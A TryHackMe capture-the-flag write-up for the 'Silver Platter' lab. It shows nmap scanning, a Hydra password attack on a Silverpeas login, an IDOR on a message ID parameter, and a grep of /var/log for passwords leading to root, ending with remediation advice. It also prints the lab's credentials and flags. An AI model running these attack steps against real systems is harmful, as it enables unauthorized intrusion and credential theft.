# 🔐 Silver Platter – TryHackMe Writeup
Platform: TryHackMe
Difficulty: Medium
Focus Areas: Web Enumeration, Authentication Bypass, IDOR, SSH Access, Privilege Escalation

# 📌 Scenario

Hack Smarter Security claims their server is secure. The objective was to:

Enumerate exposed services

Identify web vulnerabilities

Gain initial access

Escalate privileges

Capture user and root flags

# 🧭 Reconnaissance
🔎 Nmap Scan

# Initial full-port scan:

nmap -p- 10.10.X.X -v -T5

Open Ports Discovered:

22 → SSH

80 → HTTP

8080 → HTTP (Silverpeas login)

# Service Enumeration:

nmap -p 22,80,8080 -A 10.10.X.X -v -T5

Identified:

OpenSSH 8.9p1

nginx 1.18.0

Ubuntu 22.04.3 LTS

# 🌐 Web Enumeration
📂 Directory Bruteforcing
dirsearch -u http://10.10.X.X

Interesting files discovered:

/LICENSE.txt

/README.txt

# 🔍 VHost Fuzzing

Used custom script for virtual host discovery.

# 🧠 Initial Web Findings

Browsing the site revealed:

Software: Silverpeas

Username exposed in contact page: scr1ptkiddy

Login page running on port 8080

# 🔓 Exploitation
🔑 Step 1 — Wordlist Generation

Used CEWL to generate custom wordlist:

cewl http://silverplatter.thm > custom_passwords.txt

🚿 Step 2 — Password Spraying

# Used Hydra:

hydra -l scr1ptkiddy -P custom_passwords.txt silverplatter.thm -s 8080 http-post-form "/silverpeas/AuthenticationServlet:Login=^USER^&Password=^PASS^&DomainId=0:Login or password incorrect"

Valid credentials found:

Username: scr1ptkiddy
Password: adipiscing

# 🚪 Alternative Path — Authentication Bypass (CVE)

A public vulnerability (CVE-2024-36042) allows authentication bypass in Silverpeas.

# 📬 IDOR Exploitation

After login:

Manipulated message ID parameter:

/silverpeas/RSILVERMAIL/jsp/ReadMessage.jsp?ID=6


Result:
Accessed admin message containing SSH credentials.

Username: tim
Password: cm0nt!md0ntf0rg3tth!spa$$w0rdagainlol

🖥️ SSH Access
ssh tim@silverplatter.thm


# Captured user flag:

THM{c4ca4238a0b923820dcc509a6f75849b}

# ⬆️ Privilege Escalation
🔎 Step 1 — Group Enumeration

User tim belonged to adm group.

This allowed reading /var/log/auth.log.

📜 Step 2 — Log File Analysis
grep -ir "password" /var/log


Discovered:
Database password in Docker run command:

DB_PASSWORD=_Zd_zx7N823/

🔐 Step 3 — Switch User
su tyler


Confirmed:

sudo -l


Output:

(ALL : ALL) ALL

👑 Root Access
sudo su


# Captured root flag:

THM{098f6bcd4621d373cade4e832627b4f6}

# 🚨 Key Vulnerabilities Identified

- Username enumeration

- Weak password usage

- Authentication bypass (CVE)

- IDOR vulnerability

- Sensitive information disclosure in logs

- Over-permissive sudo configuration

# 🛡️ Remediation Recommendations

- Disable password authentication for SSH

- Restrict log file access

- Remove sensitive credentials from logs

- Patch Silverpeas (CVE-2024-36042)

- Implement proper access control checks for IDOR

- Enforce principle of least privilege

📎 Full Writeup PDF

📄 View Full PDF: 

silverplaterpeasthmwriteup
